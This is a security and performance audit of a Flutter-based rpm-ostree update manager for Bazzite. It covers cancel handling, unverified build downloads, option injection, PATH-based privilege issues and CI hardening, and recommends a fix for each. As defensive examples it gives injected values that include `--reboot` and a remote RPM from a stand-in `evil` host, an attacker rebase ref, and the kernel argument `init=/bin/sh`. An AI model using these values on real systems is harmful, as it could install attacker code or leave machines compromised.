# Bazzite Update Manager: Security and Performance Audit

- **Audited revision:** `9c56a30` (application version `1.3.0+4`), plus the published v1.3.0 release artifacts
- **Audit date:** 2026-12-31
- **Scope:** Flutter/Dart sources, Linux runner, packaging and install scripts, AppImage build, GitHub Actions workflows, pub dependencies
- **Changes made:** this report only. No source code was modified.

## Method and limits

Each finding is labelled with how it was established:

| Label | Meaning |
| --- | --- |
| **Reproduced** | Observed by running the relevant Dart code or script pattern, or a minimal stand-in, in a sandbox. Dart harnesses used Dart 3.12.0. |
| **Upstream source** | Confirmed by reading `pkexec`, libostree or `dbus` 0.8.1 source. |
| **Artifact / CI log** | Measured on the v1.3.0 release assets or read from the release job log. |
| **Static** | Derived from reading this repository. Not executed. |

`flutter analyze`, `flutter test` and `flutter build` were **not** run locally: the CI toolchain (Flutter 3.50.4, Dart `^3.14.4`) could not be obtained in the audit sandbox. The latest CI and release runs on `main` had passed. No real Bazzite host, `rpm-ostreed` or polkit agent was available, and startup time, RSS and frame times were **not measured**.

## Ranked summary

### Security

| ID | Severity | Finding | Evidence |
| --- | --- | --- | --- |
| S1 | **High** | Cancel does not stop privileged operations, and the UI can report "Cancelled" for a change that was applied | Reproduced + Static |
| S2 | **High** | Release build executes and ships unverified, mutable downloads | CI log + Static |
| S3 | **High** | No warning before rebasing to an unverified (unsigned) image | Reproduced + Static |
| S4 | Medium | Image reference parser corrupts non-`://` transports and digest references | Reproduced |
| S5 | Medium | Package names and image refs are not validated (option injection) | Reproduced |
| S6 | Medium | One karg field can add several kargs; dangerous edits get no warning | Upstream source + Static |
| S7 | Medium | `pkexec` and the privileged program are resolved through the user's `PATH` | Upstream source + Static |
| S8 | Medium | Any D-Bus start error, including a dismissed prompt or a Cancel, falls back to `pkexec` | Static |
| S9 | Medium | Registry requests have no response timeout or size limit | Reproduced |
| S10 | Medium | Dropped status signals leave stale deployment indices used by pin/unpin | Static |
| S11 | Medium | GitHub Actions hardening and release provenance gaps | Static |
| S12 | Low | Registry `Link` header can send the registry access token over HTTP or to another host | Reproduced |
| S13 | Low | Invalid UTF-8 in command output raises a decode error | Reproduced |
| S14 | Low | Timeouts leave processes running; some D-Bus calls never time out or leak connections | Reproduced + Static |
| S15 | Low | Exit codes 126/127 are reported with the wrong meaning | Upstream source |
| S16 | Low | `install.sh` corrupts `Exec=` for unusual `$HOME` paths and is not atomic | Reproduced |
| S17 | Low | D-Bus and CLI paths treat the same arguments differently | Static |

### Performance and size

| ID | Impact | Finding | Evidence |
| --- | --- | --- | --- |
| P1 | Medium | Log page rebuilds on every unthrottled progress tick | Static |
| P2 | Medium | Every controller notification rebuilds the shell and the active page | Static |
| P3 | Low–Medium | AppImage can be about 6% (zstd) to 14.5% (xz) smaller | Artifact |
| P4 | Low–Medium | Startup is gated on status; D-Bus decoding includes the large manifest blob | Static + Upstream source |
| P5 | Low | Filtered lists are recomputed for every visible row | Static |
| P6 | Low | Unbounded output buffers | Static |
| P7 | Low | Release flags: no split debug info; runner not stripped; partial RELRO | Artifact |
| P8 | Informational | CI caching is already adequate | CI log |

---

## Security findings

### S1. Cancel does not stop privileged operations (High)

**Locations**
- `lib/backend/system_backend.dart:264-295` (D-Bus start and fallback), `:422-429` (`cancelActiveOperation`)
- `lib/state/app_controller.dart:351-357` (`cancelOperation`), `:429-455` (result handling)

**Root causes**
1. CLI cancel calls `_activeProcess.kill(SIGTERM)`. For privileged commands that process is `pkexec`, which is setuid root, so an unprivileged parent cannot signal it. The return value is ignored.
2. While `startTransactionAddress` is pending (including while the polkit dialog is open), `_activeOpIsDbus` is `false` and `_activeProcess` is `null`, so Cancel does nothing at all. The transaction then starts.
3. `succeeded = exitCode == 0 && !_cancelRequested` treats a completed operation as cancelled.

**Reproduced:** `Process.kill(ProcessSignal.sigterm)` against a setuid-root child returned `false` and the child kept running.

**Failure scenario:** The user starts a rebase, then presses Cancel. The UI shows "Cancelling…", `rpm-ostree` finishes anyway and stages the new deployment, and the app logs "Cancelled: …" without a reboot prompt. The next reboot boots an image the user believes was rejected.

**Recommended fix**
- Keep a per-operation cancel flag in the backend. Check it after `startTransactionAddress` returns (cancel the transaction instead of starting it) and before any CLI fallback.
- For `rpm-ostree` CLI operations, cancel through the daemon (`rpm-ostree cancel` or the transaction's D-Bus `Cancel`), not by signalling `pkexec`.
- Disable Cancel for operations that cannot be cancelled, and report the real exit status. If the exit code is 0, say the change was applied and show the reboot prompt.

### S2. Release build executes and ships unverified downloads (High)

**Locations**
- `packaging/appimage/build-appimage.sh:40-55` (tool discovery and download), `:72` (execution)
- `.github/workflows/release.yml:14-15` (`contents: write` for the whole workflow)

**Root causes**
- `appimagetool` 1.9.1 is downloaded with `curl` and executed with no checksum.
- `appimagetool` then downloads the AppImage runtime from the mutable `continuous` tag. The v1.3.0 release log shows `Downloading runtime file from https://github.com/AppImage/type2-runtime/releases/download/continuous/runtime-x86_64`. The same log shows the downloaded tool identifying itself as a `continuous build`.
- The script also accepts any `appimagetool` on `PATH` or in `$APPIMAGETOOL`, and reuses a cached copy without verification.

**Exploit scenario:** A compromised upstream release or account replaces the runtime. The next release embeds it in front of the application, so it runs on every user's machine before the app does. `SHA256SUMS` is generated afterwards and therefore matches the malicious file. A malicious tool also runs inside a job that holds a write token.

**Recommended fix**
- Download a specific `appimagetool` release and a specific `type2-runtime` release, verify both against SHA-256 values committed to the repository (`sha256sum -c`), and pass the runtime with `--runtime-file`.
- Build in a job with `contents: read`; publish from a separate job that only downloads the built artifacts.

### S3. No warning for unsigned rebase references (High)

**Locations**
- `lib/ui/pages/rebase_page.dart:47-59` (one generic confirmation for all refs), `:226` (help text: "signed or custom"), `:244-250` (only an empty-string check)
- `lib/backend/commands.dart:103-120`

**Root cause:** The ref's transport is never inspected. `ostree-unverified-registry:…` and `ostree-unverified-image:…` get the same dialog as signed refs, including the reassurance that pinned deployments remain safe. A current `ostree-unverified-image:docker://` transport is also carried silently into channel switches.

**Exploit scenario:** A forum post says "paste `ostree-unverified-registry:ghcr.io/attacker/bazzite:stable` to fix your stutter". The user confirms, authenticates through a generic polkit prompt, and boots an attacker-controlled operating system.

**Recommended fix:** Allow-list `ostree-image-signed:` as the normal case. For any other transport, show a distinct destructive warning stating that signatures will **not** be verified and require explicit extra confirmation (for example, a checkbox). Also warn when the registry or namespace differs from `ghcr.io/ublue-os`.

### S4. Image reference parser corrupts some references (Medium)

**Location:** `lib/models/ostree_models.dart:303-350` (`transport`, `registry`, `repository`, `tag`)

**Root cause:** The parser assumes every reference is `<transport>://<registry>/<repo>[:tag]`.

**Reproduced**

| Current reference | Result |
| --- | --- |
| `ostree-unverified-registry:ghcr.io/ublue-os/bazzite:stable` | registry = `ostree-unverified-registry:ghcr.io`; switching to testing builds `ostree-image-signed:docker://ostree-unverified-registry:ghcr.io/ublue-os/bazzite:testing` |
| `…/ublue-os/bazzite@sha256:abcd` | repository = `ublue-os/bazzite@sha256`, tag = `abcd`; switching builds `…@sha256:testing` |

The same code path applies to `…-registry:` style signed refs such as `ostree-image-signed:registry:…` (static inference).

**Failure scenario:** Channel switching and dated-build rebases fail, and the tag list is requested from a host that does not exist. The privileged command also carries a different trust mode from the one the system uses.

**Recommended fix:** Parse the known ostree-rs-ext prefixes explicitly (`ostree-image-signed:`, `ostree-unverified-image:`, `ostree-unverified-registry:`, `ostree-remote-image:`, `ostree-remote-registry:` and their `docker://` / `registry:` forms). Split `@digest` before `:tag`. Preserve the original prefix, and disable channel buttons for unrecognised forms.

### S5. No validation of package names and refs (Medium)

**Locations**
- `lib/backend/commands.dart:114-120` (`rebase`), `:138-184` (install, uninstall, override remove/reset)
- `lib/ui/pages/packages_page.dart:33-39` (`_parsePackages`), `lib/ui/pages/rebase_page.dart:244-250`
- `lib/models/ostree_models.dart:633-634` (`displayCommand` joins without quoting)

**Root cause:** User text is only trimmed and split. No leading-`-` rejection and no `--` separator. There is no shell, so this is **not** shell injection, but `rpm-ostree` parses leading-dash values as options.

**Reproduced**
- `installPackages(['--reboot', '--allow-inactive', 'https://evil/x.rpm'])` is passed through unchanged.
- `rebase('--reboot')` produces `pkexec rpm-ostree rebase --reboot`.
- `overrideRemove(['-r'])` passes `-r`.
- A ref containing a space is displayed ambiguously even though it is one argument.

**Exploit scenario:** A copied "install these packages" line includes `--reboot` or a remote RPM, so the user's one authentication reboots the machine or layers an unexpected package.

**Recommended fix**
- Reject any package or ref that starts with `-`.
- Validate package names against a conservative pattern such as `^[A-Za-z0-9][A-Za-z0-9._+~^-]*$`; handle local paths or URLs, if wanted, as a separate and clearly labelled action.
- Validate refs against the parser from S4.
- Add `--` before positionals as defence in depth, after confirming each `rpm-ostree` subcommand honours it.
- Quote arguments in `displayCommand`.

GHCR tags and deployment indices are not typed by the user. Tags are always appended after a transport prefix in one argument, and indices are integers.

### S6. Kernel argument splitting and missing warnings (Medium)

**Locations**
- `lib/backend/commands.dart:209-252` (`appendKarg`, `deleteKarg`, `replaceKarg`)
- `lib/ui/pages/kargs_page.dart:35-41` (`_isCritical`), `:43-82` (`_editArg`), `:268-288` (delete warning)

**Root causes**
- libostree's `ostree_kernel_args_append` splits its input on unquoted spaces, so one `--append=` value can add several arguments (**Upstream source**).
- `replaceKarg` builds `key=old=new`, but libostree splits old from new at the **first** `=`. Replacing a value that contains `=` (for example `rootflags=subvol=…` or `root=UUID=…`) cannot match and fails (**Upstream source**). It fails closed.
- Only deletion checks `_isCritical`. Append and replace never warn, and replacing with a different key is a delete of the old argument plus an append.

**Failure scenario:** Appending `quiet init=/bin/sh`, or editing `root=…` into something else, is confirmed with a routine dialog and can leave the next deployment unbootable or insecure.

**Recommended fix:** Require exactly one argument per action (reject unquoted whitespace and control characters). Apply the critical check to append, replace and delete, covering `root`, `rootflags`, `rootfstype`, `rd.*`, `ostree*`, `boot`, `init`, `rdinit`, `systemd.unit` and security toggles such as `selinux`, `enforcing` and `mitigations`. For values containing `=`, use `--delete=<old> --append=<new>`.

### S7. PATH-based resolution of privileged commands (Medium)

**Locations**
- `lib/models/ostree_models.dart:628-631`
- `lib/backend/system_backend.dart:84-89`, `:314-317`, `:333-336`

**Root cause:** `pkexec`, `rpm-ostree`, `ostree`, `systemctl`, `uupd` and `journalctl` are bare names. The app resolves `pkexec` from the user's `PATH`. `pkexec` in turn resolves a relative program name with the **caller's** `PATH` before it sanitises the environment (**Upstream source**).

**Exploit scenario:** Malware already running as the user drops `~/.local/bin/rpm-ostree` (or a fake `pkexec` that imitates the password prompt). At the next update the user authenticates and the planted file runs as root. The real polkit dialog shows the program path, but users rarely check it. This escalates an existing user-level compromise; it needs no other flaw.

**Recommended fix:** Use absolute paths (`/usr/bin/pkexec`, `/usr/bin/rpm-ostree`, `/usr/bin/ostree`, `/usr/bin/systemctl`, `/usr/bin/uupd`, `/usr/bin/journalctl`) for execution and in the displayed command.

### S8. Unconditional fallback from D-Bus to `pkexec` (Medium)

**Location:** `lib/backend/system_backend.dart:266-295`

**Root cause:** Every exception is treated as "D-Bus unavailable": polkit denial, a dismissed authentication dialog, "transaction already in progress", invalid package, or a lost reply after the daemon accepted the request.

**Failure scenario:** The user dismisses the authentication dialog (or presses Cancel), and a second `pkexec` prompt immediately appears for the same change. A lost reply can lead to the operation being submitted twice.

**Recommended fix:** Fall back only for errors that prove the request never reached a usable service (`ServiceUnknown`, `UnknownMethod`, connection failure). Surface authorisation, busy and validation errors, and stop if cancel was requested.

### S9. Registry fetches have no response timeout or size limit (Medium)

**Location:** `lib/backend/ghcr_service.dart:9` (only `connectionTimeout`), `:29-33`, `:74-77`

**Root cause:** `req.close()` and body reads have no deadline or byte cap. A non-200 body is placed verbatim in the exception shown in the UI (`:36-38`).

**Reproduced:** A server that accepted the request and never completed the response left `fetchTags` pending until the test harness gave up after 30 s.

**Failure scenario:** On a captive portal or stalled connection, the tag spinner never ends. `loadingTags` stays `true`, so revisiting the page does not retry. A huge response is buffered entirely in memory.

**Recommended fix:** Apply an overall timeout per request (abort the request on expiry), stream the body with a cap (for example 2 MiB), truncate error text, and close the `HttpClient` on dispose.

TLS verification uses the Dart defaults and is not disabled. The token is an anonymous pull token; no user secret is sent. The 10-page cap (`:17`, `:28`) truncates silently, but is not currently reached: `ublue-os/bazzite` needed 2 pages (1,642 tags).

### S10. Stale deployment indices (Medium)

**Locations**
- `lib/state/app_controller.dart:201-203` (refresh requests are dropped while one is in flight)
- `lib/ui/pages/overview_page.dart:362-378`, `:431-445`; `lib/backend/commands.dart:11-23`

**Root cause:** A change signal that arrives during a fetch is discarded rather than queued. Pin and unpin then use a positional index captured from the last snapshot.

**Failure scenario:** A background update (`uupd`) stages a deployment, shifting indices. The UI still shows the old list, and "Pin #1" pins a different deployment. The one the user wanted to protect is later garbage-collected.

**Recommended fix:** Set a "refresh again" flag when a request is coalesced. Before pin or unpin, re-read status and resolve the index from the deployment's ID or checksum.

A related cache issue: `refreshRegistryTags` (`:300-321`) is keyed by repository only, not registry. If the Rebase page opens before status arrives, it loads the default `ublue-os/bazzite-nvidia` tags and does not reload until revisited.

### S11. CI/CD supply chain (Medium)

| Location | Issue | Fix |
| --- | --- | --- |
| `.github/workflows/ci.yml:19,22,86`; `release.yml:28,50,120` | Actions pinned by mutable tag, including third-party `subosito/flutter-action` and `softprops/action-gh-release` | Pin to full commit SHAs; let Dependabot update them |
| `release.yml:14-15` | `contents: write` also applies to build and test steps | Default `contents: read`; grant write only to a publish job |
| `release.yml:28` | `persist-credentials` defaults to `true`, leaving the token in git config while dependencies and tools run | `persist-credentials: false` |
| `release.yml:36` | `${{ inputs.version }}` is interpolated into the shell script before the version check. Only users who can dispatch the workflow can exploit it | Pass it through `env:` and quote `"$INPUT_VERSION"` |
| `release.yml:123` | `target_commitish: main` while a manual dispatch may build another ref, so the tag can point at different source from the binaries | Use `${{ github.sha }}` or require `main` |
| `release.yml` (publish) | No attestation or signature. `SHA256SUMS` is served with the files, so it detects corruption only. The zsync update channel is unsigned | Add `actions/attest-build-provenance` and/or sign the checksums |
| `ci.yml:36`, `release.yml:69` | `flutter pub get` may re-resolve dependencies | `flutter pub get --enforce-lockfile` |
| Both workflows | No `timeout-minutes`; `ci.yml` has no `concurrency` | Add both |

The release log also warns that `actions/checkout@v4` and `softprops/action-gh-release@v2` target the deprecated Node 20 runtime.

### S12. Registry token follows arbitrary pagination links (Low)

**Location:** `lib/backend/ghcr_service.dart:92-101`, used at `:29-30`

**Root cause:** `_parseNextLink` accepts any absolute `http://` or `https://` URL. A relative value without a leading `/` is concatenated onto the host, so `@other.host/x` also changes the host.

**Reproduced:** `Link: <http://…>; rel="next"` caused the `Authorization` header, including the registry token, to be sent in cleartext to that address. HTTP 302 redirects are **not** affected: Dart dropped the header.

**Impact:** Requires a malicious or compromised registry, and only an anonymous pull token is exposed.

**Recommended fix:** Resolve with `currentUri.resolve(target)` and require `https` with the original host and port.

### S13. Decode errors on command output (Low)

**Location:** `lib/backend/system_backend.dart:319-328`, `:342-373`

**Root cause:** `utf8.decoder` rejects malformed input, and `.asFuture()` subscriptions are not awaited until after the process exits.

**Reproduced:** With the same `.listen().asFuture()` pattern, one invalid byte produced an unhandled `FormatException`. In the app this can lose output or report a successful command as failed (inference).

**Recommended fix:** `const Utf8Decoder(allowMalformed: true)`, explicit `onError` handlers, and drain `journalctl` stderr.

### S14. Timeouts and resource cleanup (Low)

- `lib/backend/system_backend.dart:79-90`: `Process.run(...).timeout()` abandons the future but leaves the child running (**Reproduced**). Use `Process.start` and kill on timeout.
- `lib/backend/rpm_ostree_dbus.dart:449-491`, `:609-616`: the transaction method calls, `Start` and `finished.future` have no deadline. A hung daemon leaves the app permanently busy.
- `lib/backend/rpm_ostree_dbus.dart:307-331`: if the probe fails, the new `DBusClient.system()` is never closed, so each status refresh on a host without `rpm-ostreed` can leak a connection.
- `lib/backend/rpm_ostree_dbus.dart:418-434`: `_registeredClient` is not reset if the daemon restarts.
- `lib/backend/system_backend.dart:312-316`: killing `systemctl start` does not stop `uupd-manual.service`, so Cancel is ineffective here too (see S1).

### S15. Misleading exit-code messages (Low)

**Location:** `lib/backend/commands.dart:270-277`

`pkexec` returns 126 when the user dismisses the dialog and 127 when authorisation fails or another error occurs (**Upstream source**). The app says "pkexec not found" for 127, which hides a denied authorisation. It also applies both meanings to non-`pkexec` commands.

**Fix:** For privileged commands use "Authentication dismissed" (126) and "Not authorised or could not run" (127), keeping stderr as detail.

### S16. Installer quoting and atomicity (Low)

**Locations:** `packaging/install.sh:11-21`, `packaging/bazzite-ostree-manager.desktop:6`

- `sed "s|__INSTALL_DIR__|${APP_DIR}|g"` treats `&`, `\` and `|` in `$HOME` specially, and `Exec=` is not quoted. **Reproduced:** `HOME=/…/a b&c` produced `Exec=/…/a b__INSTALL_DIR__c/.local/share/…`.
- `rm -rf "${APP_DIR}"` runs before the new bundle is copied or checked, even while the app is running. A failed copy destroys the previous install.

**Fix:** Escape the sed replacement and quote the `Exec` value as the Desktop Entry spec requires. Copy into a temporary sibling directory, then rename it into place.

### S17. Backend behaviour differs for the same input (Low)

**Location:** `lib/backend/rpm_ostree_dbus.dart:79-115`

The D-Bus path silently discards dash-prefixed install/uninstall values and unknown cleanup flags, while the CLI path passes them on. The confirmation dialog always shows the `pkexec` CLI command, even when D-Bus will be used. Validate once (S5) and reject unsupported arguments in both paths.

### Lower-priority observations

- `packaging/appimage/AppRun:6-7` exports `LD_LIBRARY_PATH` and `XDG_DATA_DIRS`, which unprivileged child processes inherit. Restore the original values when spawning system tools.
- `lib/main.dart:12-16`: `--demo`, `--demo-op` and `--fixtures=` work in release builds. A modified launcher could show fabricated "up to date" status. Demo mode is labelled in the sidebar.

### Areas checked with no finding

- **Single-instance IPC** (`linux/runner/my_application.cc:19-36, 65-84, 114-119`): uses `GApplication` uniqueness on the session bus. There is no custom socket, lock file or permission to secure. Arguments from a second launch are not forwarded to the running window, which is a functional limitation only.
- **D-Bus signal spoofing:** `dbus` 0.8.1 filters signals by the resolved unique sender name (**Upstream source**). The peer transaction address comes from that trusted system service.
- **Temporary files:** the application writes none. `scripts/package-all.sh:33-34` uses `mktemp -d` with a cleanup trap.
- **Shell injection:** all process calls pass argument vectors; `runInShell` is not used.
- **Demo `--dialog=rebase`** (`lib/ui/app_shell.dart:88-111`): shows the dialog and discards the result; nothing is executed.

### Dependencies

- `pubspec.yaml:9-18` uses caret ranges; `pubspec.lock` pins versions with content hashes. There are no git or path dependencies.
- `dbus` 0.8.1 (publisher `canonical.com`) and `material_ui` 1.14.0 (publisher `flutter.dev`) were the latest published versions at audit time.
- The GitHub Advisory Database returned no advisories for the checked packages (`dbus`, `material_ui`, `xml`, `args`, `ffi`, `intl`) or actions. This is not proof of absence.
- Enforce the lockfile in CI (S11) and enable Dependabot for `pub` and `github-actions`.

---

## Performance and size findings

### P1. Log page rebuilds on unthrottled progress (Medium)

**Locations:** `lib/ui/pages/log_page.dart:67-73`; `lib/state/app_controller.dart:409-414`; `lib/backend/rpm_ostree_dbus.dart:553-581`

Log text is throttled to about 10 Hz, but `progressNotifier` is not, and the log page merges both into one `ListenableBuilder` around the whole page. Every D-Bus progress signal can rebuild the toolbar and visible log rows.

**Fix:** Wrap only the progress widget in a `ValueListenableBuilder`, and throttle progress to the same interval.

### P2. Broad rebuild scope (Medium)

**Locations:** `lib/ui/app_shell.dart:82, 124-126`; page builders at `overview_page.dart:22-23`, `updates_page.dart:64-65`, `rebase_page.dart:75-76`, `packages_page.dart:43-44`, `kargs_page.dart:85-86`, `settings_page.dart:20-21`

The shell calls `setState` on every `AppController` notification, and the active page also listens to the same controller. Startup alone produces several notifications, each rebuilding sidebar and page.

**Fix:** Let the sidebar listen only to the values it shows (version, channel, daemon state, staged flag) and leave page updates to the page listeners.

`PageScaffold` (`lib/ui/widgets/common_widgets.dart:42-51`) puts each page body in one sliver child, so package and karg rows are built eagerly. This is fine at typical sizes.

### P3. AppImage compression (Low–Medium)

**Location:** `packaging/appimage/build-appimage.sh:65-68`

v1.3.0 AppImage: 10,369,528 bytes, of which the runtime is 944,632. The squashfs is zstd with 128 KiB blocks (9,423,595 bytes). The extracted payload was recompressed:

| Setting | squashfs bytes | Change |
| --- | --- | --- |
| zstd-22, 128 KiB | 9,359,360 | −0.7% |
| zstd-22, 1 MiB blocks | 8,814,592 | −6.5% |
| xz, 1 MiB blocks | 8,056,832 | −14.5% |

**Fix:** Pass zstd level 22 and 1 MiB blocks with `--mksquashfs-opt`. Measure cold-start time before considering xz, and confirm the pinned runtime supports it. Larger blocks may also affect startup.

Largest extracted files: `libflutter_linux_gtk.so` 17.5 MB, `libapp.so` 6.6 MB, `icudtl.dat` 0.86 MB, fonts 0.40 MB. Icon tree-shaking works (MaterialIcons is 8 KB). The `ink_sparkle` shader is shipped twice (about 22 KB each); demo assets are about 4.5 KB.

### P4. Startup sequence and decoding (Low–Medium)

**Locations:** `lib/state/app_controller.dart:182-189`; `lib/backend/rpm_ostree_dbus.dart:59-61, 168, 214`; `lib/backend/system_backend.dart:106-119, 188-247`

- Kargs, timers and `uupd` status wait for the status fetch although they are independent. Include all four in one `Future.wait`.
- The CLI path parses JSON in an isolate, but D-Bus replies are decoded on the main isolate. The comment says `base-commit-meta` is never unpacked; `dbus` 0.8.1 decodes the whole message before the app skips the key (**Upstream source**). Measure this on a real host, and correct the comment.
- `uupd` detection runs `systemctl` and `journalctl` at startup (and possibly `which`). Defer log retrieval until it is displayed.

### P5. Repeated list filtering (Low)

**Locations:** `lib/ui/pages/updates_page.dart:39-56, 568-586`; `lib/ui/pages/rebase_page.dart:61-71, 176-192`

The `_filtered` and `_filteredTags` getters rescan the whole list on each access, including once per built row. Rows are still built lazily, so cost is proportional to visible rows × list size, not list size squared. With about 1,650 tags this may be noticeable while typing. Compute once per `build` into a local variable.

### P6. Unbounded output buffers (Low)

- `lib/state/app_controller.dart:52-72`: the log keeps 2,000 entries (good), but an entry's length is unlimited.
- `lib/state/app_controller.dart:325-336, 396-406`: `checkForUpdates` output and `stderrLines` grow without limit, although only the last stderr line is used.
- Cap line length and keep bounded tails.

### P7. Release build flags and hardening (Low)

**Locations:** `.github/workflows/ci.yml` and `release.yml` build steps, `scripts/package-all.sh:28`, `linux/CMakeLists.txt:42-47`

- No `--split-debug-info` (with optional `--obfuscate`) is used. It would likely shrink `libapp.so`; the gain was not measured. Archive the symbol files if enabled.
- `libapp.so` and `libflutter_linux_gtk.so` are already stripped. The runner is not; stripping saves only about 4.5 KB.
- The runner is PIE with `GNU_RELRO` but no `BIND_NOW`. Add `-Wl,-z,relro,-z,now` for full RELRO.
- `scripts/package-all.sh:43` creates a non-reproducible tarball. Set `--sort=name --owner=0 --group=0 --mtime=@$SOURCE_DATE_EPOCH` and use `gzip -n`.

### P8. CI caching (Informational)

The v1.3.0 release job took about 2 minutes: Flutter setup 19 s, apt packages 14 s, build 27 s, tests 13 s. The Flutter cache was hit. Caching apt packages would save little and add complexity; no change is recommended.

---

## Suggested order of work

1. **S1**: make Cancel truthful and effective.
2. **S2**, **S11**: pin and verify build inputs, and split publish permissions.
3. **S3**, **S4**, **S5**, **S6**: one shared validation layer for refs, packages and kargs, with warnings.
4. **S7**, **S8**: absolute paths and narrow D-Bus fallback.
5. **S9**, **S10**: network limits and reliable status refresh.
6. Remaining Low items, then **P1–P4** after profiling on real hardware.

Useful regression tests: cancel during D-Bus authorisation, the reference forms in S4, dash-prefixed input, multi-word and `=`-containing kargs, a stalled registry response, and a cross-host `Link` header.
